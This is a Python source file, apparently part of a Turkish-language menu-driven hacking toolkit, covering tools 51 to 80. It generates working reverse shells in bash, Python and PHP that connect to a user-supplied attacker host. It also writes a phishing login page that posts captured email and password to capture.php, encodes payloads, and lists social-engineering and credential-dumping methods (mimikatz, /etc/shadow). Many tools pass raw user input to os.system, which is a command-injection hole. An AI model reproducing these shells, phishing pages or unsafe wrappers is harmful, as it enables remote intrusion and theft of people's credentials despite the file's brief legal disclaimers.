import os
from config import R, G, Y, B, M, C, W, X, seperator

class AdvancedSecurityTools:
    
    @staticmethod
    def tool_51_reverse_shell_generator():
        seperator("TOOL 51: REVERSE SHELL GENERATOR")
        lhost = input(f"{W}LHOST (Attack IP): {X}").strip()
        lport = input(f"{W}LPORT (Port): {X}").strip()
        shells = {
            "1": ("Bash", f"bash -i >& /dev/tcp/{lhost}/{lport} 0>&1"),
            "2": ("Python", f"python -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect((\"{lhost}\",{lport}));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);p=subprocess.call([\"/bin/sh\",\"-i\"]);'"),
            "3": ("PHP", f"php -r '$sock=fsockopen(\"{lhost}\",{lport});exec(\"/bin/sh -i <&3 >&3 2>&3\");'"),
        }
        print(f"\n{G}[*] Reverse Shell Turleri:{X}\n")
        for key, (name, _) in shells.items():
            print(f"{W}[{key}] {name}{X}")
        choice = input(f"\n{W}Sec (1-3): {X}").strip()
        if choice in shells:
            shell_name, shell_cmd = shells[choice]
            print(f"\n{G}[+] {shell_name} Reverse Shell:{X}\n")
            print(f"{C}{shell_cmd}{X}\n")
    
    @staticmethod
    def tool_52_payload_encoder():
        seperator("TOOL 52: PAYLOAD ENCODER")
        payload = input(f"{W}Payload: {X}").strip()
        print(f"\n{Y}[*] Encoding turleri:{X}\n")
        print(f"{W}[1] Base64{X}")
        print(f"{W}[2] URL Encode{X}")
        print(f"{W}[3] Hex Encode{X}")
        choice = input(f"\n{W}Sec (1-3): {X}").strip()
        print(f"\n{G}[+] Encoded Payload:{X}\n")
        if choice == '1':
            import base64
            encoded = base64.b64encode(payload.encode()).decode()
            print(f"{C}{encoded}{X}")
        elif choice == '2':
            from urllib.parse import quote
            encoded = quote(payload)
            print(f"{C}{encoded}{X}")
        elif choice == '3':
            encoded = payload.encode().hex()
            print(f"{C}{encoded}{X}")
    
    @staticmethod
    def tool_53_binary_analysis():
        seperator("TOOL 53: BINARY ANALYSIS")
        filepath = input(f"{W}Binary dosya yolu: {X}").strip()
        if not os.path.exists(filepath):
            print(f"{R}[!] Dosya bulunamadi!{X}")
            return
        print(f"\n{Y}[*] Binary analiz basliyor...{X}\n")
        cmd = f"file {filepath}"
        print(f"{G}[+] Dosya Tipi:{X}")
        os.system(cmd)
        print(f"\n{G}[+] Icindeki Strings:{X}\n")
        cmd = f"strings {filepath} | head -20"
        os.system(cmd)
    
    @staticmethod
    def tool_54_memory_forensics():
        seperator("TOOL 54: MEMORY FORENSICS")
        print(f"\n{Y}[*] Volatility ile bellek analizi...{X}\n")
        dump_file = input(f"{W}Memory dump dosyasi: {X}").strip()
        if os.path.exists(dump_file):
            print(f"{G}[+] Processes:{X}\n")
            cmd = f"volatility -f {dump_file} windows.pslist"
            os.system(cmd)
        else:
            print(f"{R}[!] Dosya bulunamadi{X}")
    
    @staticmethod
    def tool_55_log_analysis():
        seperator("TOOL 55: LOG ANALYSIS")
        logfile = input(f"{W}Log dosya yolu: {X}").strip()
        if not os.path.exists(logfile):
            print(f"{R}[!] Dosya bulunamadi!{X}")
            return
        print(f"\n{Y}[*] Log analiz basliyor...{X}\n")
        print(f"{G}[+] En sik goruleeen IP'ler:{X}\n")
        cmd = f"cat {logfile} | grep -oE '\\b([0-9]{{1,3}}\\.?){{4}}\\b' | sort | uniq -c | sort -rn | head -10"
        os.system(cmd)
    
    @staticmethod
    def tool_56_pcap_analyzer():
        seperator("TOOL 56: PCAP FILE ANALYZER")
        pcap_file = input(f"{W}PCAP dosya yolu: {X}").strip()
        if not os.path.exists(pcap_file):
            print(f"{R}[!] Dosya bulunamadi!{X}")
            return
        print(f"\n{Y}[*] PCAP analiz basliyor...{X}\n")
        print(f"{G}[+] Paketlerin Ozeti:{X}\n")
        cmd = f"tshark -r {pcap_file} | head -20"
        os.system(cmd)
    
    @staticmethod
    def tool_57_ssl_certificate_generator():
        seperator("TOOL 57: SSL CERTIFICATE GENERATOR")
        domain = input(f"{W}Domain adi: {X}").strip()
        days = input(f"{W}Gecerlilik gunu (365): {X}").strip() or "365"
        print(f"\n{Y}[*] SSL sertifikasi olusturuluyor...{X}\n")
        cmd = f"openssl req -x509 -newkey rsa:4096 -keyout key.pem -out cert.pem -days {days} -nodes -subj '/CN={domain}'"
        os.system(cmd)
        print(f"\n{G}[+] Sertifika olusturuldu!{X}")
        print(f"    key.pem - Private Key")
        print(f"    cert.pem - Certificate")
    
    @staticmethod
    def tool_58_port_forwarding():
        seperator("TOOL 58: PORT FORWARDING")
        local_port = input(f"{W}Lokal Port: {X}").strip()
        remote_host = input(f"{W}Uzak Host: {X}").strip()
        remote_port = input(f"{W}Uzak Port: {X}").strip()
        print(f"\n{Y}[*] Port forwarding ayarlanıyor...{X}\n")
        cmd = f"ssh -L {local_port}:{remote_host}:{remote_port} user@{remote_host}"
        print(f"{C}{cmd}{X}\n")
        print(f"{Y}Yukaridaki komutu calistiirin{X}")
    
    @staticmethod
    def tool_59_traffic_analyzer():
        seperator("TOOL 59: TRAFFIC ANALYZER")
        interface = input(f"{W}Ag Arayuzu (eth0): {X}").strip() or "eth0"
        packet_count = input(f"{W}Paket Sayisi (100): {X}").strip() or "100"
        print(f"\n{Y}[*] Trafik analizi basliyor...{X}\n")
        cmd = f"tcpdump -i {interface} -n -c {packet_count}"
        os.system(cmd)
    
    @staticmethod
    def tool_60_vulnerability_scanner_advanced():
        seperator("TOOL 60: ADVANCED VULNERABILITY SCANNER")
        target = input(f"{W}Hedef: {X}").strip()
        print(f"\n{Y}[*] Zafiyet taramasi basliyor...{X}\n")
        print(f"{G}[+] Nmap NSE Scripts ile tarama:{X}\n")
        cmd = f"nmap -sV --script vuln {target}"
        os.system(cmd)
    
    @staticmethod
    def tool_61_social_engineering_simulator():
        seperator("TOOL 61: SOCIAL ENGINEERING SIMULATOR")
        print(f"\n{Y}[*] Sosyal Muhendislik Simulasyonu{X}\n")
        print(f"{W}Saldiri Turleri:{X}")
        print(f"[1] Phishing Email")
        print(f"[2] Pretexting Sahnesi")
        print(f"[3] Baiting Stratejisi")
        choice = input(f"\n{W}Sec (1-3): {X}").strip()
        scenarios = {
            "1": "Phishing Email - Kurbana sahte bir web sitesi linki gonderin",
            "2": "Pretexting - Kurban olarak davranip bilgi almay deneyin",
            "3": "Baiting - Kurban cihazin ustune enfekte USB birakın",
        }
        if choice in scenarios:
            print(f"\n{G}[+] Senaryo:{X}\n{C}{scenarios[choice]}{X}\n")
            print(f"{R}[!] YASAL: Bu sadece egitim amacili ve izin ile yapilmalidir!{X}")
    
    @staticmethod
    def tool_62_phishing_template_generator():
        seperator("TOOL 62: PHISHING TEMPLATE GENERATOR")
        target_site = input(f"{W}Hedef Site: {X}").strip()
        print(f"\n{Y}[*] Phishing sablonu olusturuluyor...{X}\n")
        html_template = f"""<!DOCTYPE html>
<html>
<head>
    <title>{target_site} - Login</title>
</head>
<body>
    <h2>Login to {target_site}</h2>
    <form method="POST" action="capture.php">
        <input type="email" name="email" placeholder="Email" required>
        <input type="password" name="password" placeholder="Password" required>
        <button type="submit">Login</button>
    </form>
</body>
</html>"""
        filename = f"phishing_{target_site}.html"
        with open(filename, 'w') as f:
            f.write(html_template)
        print(f"{G}[+] Sablon olusturuldu: {filename}{X}")
        print(f"{R}[!] YASAL UYARI: Bu sadece egitim ve izin ile kullanilmalidir!{X}")
    
    @staticmethod
    def tool_63_email_header_analyzer():
        seperator("TOOL 63: EMAIL HEADER ANALYZER")
        print(f"{W}Email basligini yapistirin (Ctrl+D ile bitirin):{X}\n")
        lines = []
        try:
            while True:
                line = input()
                lines.append(line)
        except EOFError:
            pass
        print(f"\n{G}[+] Email Analizi:{X}\n")
        if lines:
            for line in lines:
                if "From:" in line:
                    print(f"{W}Gonderlen:{X} {C}{line}{X}")
                elif "To:" in line:
                    print(f"{W}Alan:{X} {C}{line}{X}")
                elif "Date:" in line:
                    print(f"{W}Tarih:{X} {C}{line}{X}")
    
    @staticmethod
    def tool_64_domain_reputation_checker():
        seperator("TOOL 64: DOMAIN REPUTATION CHECKER")
        domain = input(f"{W}Domain: {X}").strip()
        print(f"\n{Y}[*] Domain itibaρι kontrol ediliyor...{X}\n")
        print(f"{G}[+] Domain: {domain}{X}")
        print(f"{C}VirusTotal: https://www.virustotal.com/gui/home/search{X}")
        print(f"{C}URLhaus: https://urlhaus.abuse.ch/{X}")
    
    @staticmethod
    def tool_65_dns_enumeration():
        seperator("TOOL 65: DNS ENUMERATION")
        domain = input(f"{W}Domain: {X}").strip()
        print(f"\n{Y}[*] DNS enumeration basliyor...{X}\n")
        cmd = f"nslookup -type=ANY {domain}"
        os.system(cmd)
    
    @staticmethod
    def tool_66_zone_transfer_test():
        seperator("TOOL 66: ZONE TRANSFER TEST")
        domain = input(f"{W}Domain: {X}").strip()
        nameserver = input(f"{W}Nameserver: {X}").strip()
        print(f"\n{Y}[*] Zone transfer testi basliyor...{X}\n")
        cmd = f"dig @{nameserver} {domain} axfr"
        os.system(cmd)
    
    @staticmethod
    def tool_67_subdomain_enumeration():
        seperator("TOOL 67: SUBDOMAIN ENUMERATION")
        domain = input(f"{W}Domain: {X}").strip()
        print(f"\n{Y}[*] Subdomain enumeration basliyor...{X}\n")
        subdomains = ["www", "mail", "ftp", "localhost", "webmail", "smtp", "pop", "ns1", "webdisk", "ns2", "cpanel", "whm", "autodiscover", "autoconfig"]
        print(f"{G}[+] Denenen subdomainler:{X}\n")
        import socket
        for sub in subdomains:
            try:
                full_domain = f"{sub}.{domain}"
                ip = socket.gethostbyname(full_domain)
                print(f"{G}[+] {full_domain} -> {ip}{X}")
            except:
                pass
    
    @staticmethod
    def tool_68_website_screenshots():
        seperator("TOOL 68: WEBSITE SCREENSHOTS")
        url = input(f"{W}Website URL: {X}").strip()
        print(f"\n{Y}[*] Website screenshot aliniyor...{X}\n")
    
    @staticmethod
    def tool_69_robots_txt_analyzer():
        seperator("TOOL 69: ROBOT.TXT ANALYZER")
        domain = input(f"{W}Domain: {X}").strip()
        print(f"\n{Y}[*] Robots.txt analiz ediliyor...{X}\n")
        try:
            import requests
            url = f"http://{domain}/robots.txt"
            response = requests.get(url, timeout=5)
            if response.status_code == 200:
                print(f"{G}[+] Robots.txt Bulundu:{X}\n")
                print(response.text)
            else:
                print(f"{Y}[!] Robots.txt bulunamadi{X}")
        except:
            print(f"{R}[!] Hata{X}")
    
    @staticmethod
    def tool_70_favicon_hash_identifier():
        seperator("TOOL 70: FAVICON HASH IDENTIFIER")
        url = input(f"{W}Website URL: {X}").strip()
        print(f"\n{Y}[*] Favicon hash hesaplamaniyor...{X}\n")
    
    @staticmethod
    def tool_71_exploit_database_search():
        seperator("TOOL 71: EXPLOIT DATABASE SEARCH")
        keyword = input(f"{W}Arama Terimi: {X}").strip()
        print(f"\n{Y}[*] Exploit Database aranıyor...{X}\n")
        cmd = f"searchsploit {keyword}"
        os.system(cmd)
    
    @staticmethod
    def tool_72_exif_data_extractor():
        seperator("TOOL 72: EXIF DATA EXTRACTOR")
        imagefile = input(f"{W}Resim Dosyasi Yolu: {X}").strip()
        if not os.path.exists(imagefile):
            print(f"{R}[!] Dosya bulunamadi!{X}")
            return
        print(f"\n{Y}[*] EXIF verileri cikariliyor...{X}\n")
        cmd = f"exiftool {imagefile}"
        os.system(cmd)
    
    @staticmethod
    def tool_73_steganography():
        seperator("TOOL 73: STEGANOGRAPHY")
        print(f"\n{W}Secim:{X}")
        print(f"[1] Resim Gombe (Hide)")
        print(f"[2] Resimden Cikartma (Extract)")
        choice = input(f"\n{W}Sec (1-2): {X}").strip()
        if choice == "1":
            print(f"{Y}[*] Dosya gomuluyyor...{X}\n")
        elif choice == "2":
            print(f"{Y}[*] Dosya cikariliyor...{X}\n")
    
    @staticmethod
    def tool_74_qr_code_tool():
        seperator("TOOL 74: QR CODE GENERATOR/SCANNER")
        print(f"\n{W}Secim:{X}")
        print(f"[1] QR Code Olustur")
        print(f"[2] QR Code Oku")
    
    @staticmethod
    def tool_75_gpg_encryption():
        seperator("TOOL 75: GPG ENCRYPTION/DECRYPTION")
        print(f"\n{W}Secim:{X}")
        print(f"[1] Sifre")
        print(f"[2] Sifrenin Coz")
    
    @staticmethod
    def tool_76_credential_dumper():
        seperator("TOOL 76: CREDENTIAL DUMPER SIMULATOR")
        print(f"\n{Y}[*] Credential Dumping Yontemleri:{X}\n")
        print(f"{W}[1] Windows NTLM Hash (mimikatz){X}")
        print(f"{W}[2] Linux /etc/shadow{X}")
    
    @staticmethod
    def tool_77_permission_analyzer():
        seperator("TOOL 77: PERMISSION ANALYZER")
        filepath = input(f"{W}Dosya/Klasor Yolu: {X}").strip()
        if not os.path.exists(filepath):
            print(f"{R}[!] Dosya bulunamadi!{X}")
            return
        print(f"\n{Y}[*] Izinler analiz ediliyor...{X}\n")
        cmd = f"ls -la {filepath}"
        os.system(cmd)
    
    @staticmethod
    def tool_78_service_enumeration():
        seperator("TOOL 78: SERVICE ENUMERATION")
        target = input(f"{W}Hedef IP: {X}").strip()
        print(f"\n{Y}[*] Servis enumeration basliyor...{X}\n")
        cmd = f"nmap -sV -sC -p- {target}"
        os.system(cmd)
    
    @staticmethod
    def tool_79_banner_grabbing():
        seperator("TOOL 79: BANNER GRABBING")
        target = input(f"{W}Hedef IP: {X}").strip()
        port = input(f"{W}Port (80): {X}").strip() or "80"
        print(f"\n{Y}[*] Banner grabbing basliyor...{X}\n")
        import socket
        try:
            sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            sock.connect((target, int(port)))
            sock.send(b"HEAD / HTTP/1.0\r\n\r\n")
            response = sock.recv(1024).decode()
            print(f"{G}[+] Banner:{X}\n")
            print(f"{C}{response}{X}")
            sock.close()
        except Exception as e:
            print(f"{R}[!] Hata: {e}{X}")
    
    @staticmethod
    def tool_80_protocol_fuzzer():
        seperator("TOOL 80: PROTOCOL FUZZER")
        target = input(f"{W}Hedef Host: {X}").strip()
        port = input(f"{W}Port: {X}").strip()
        print(f"\n{Y}[*] Protocol fuzzing basliyor...{X}\n")
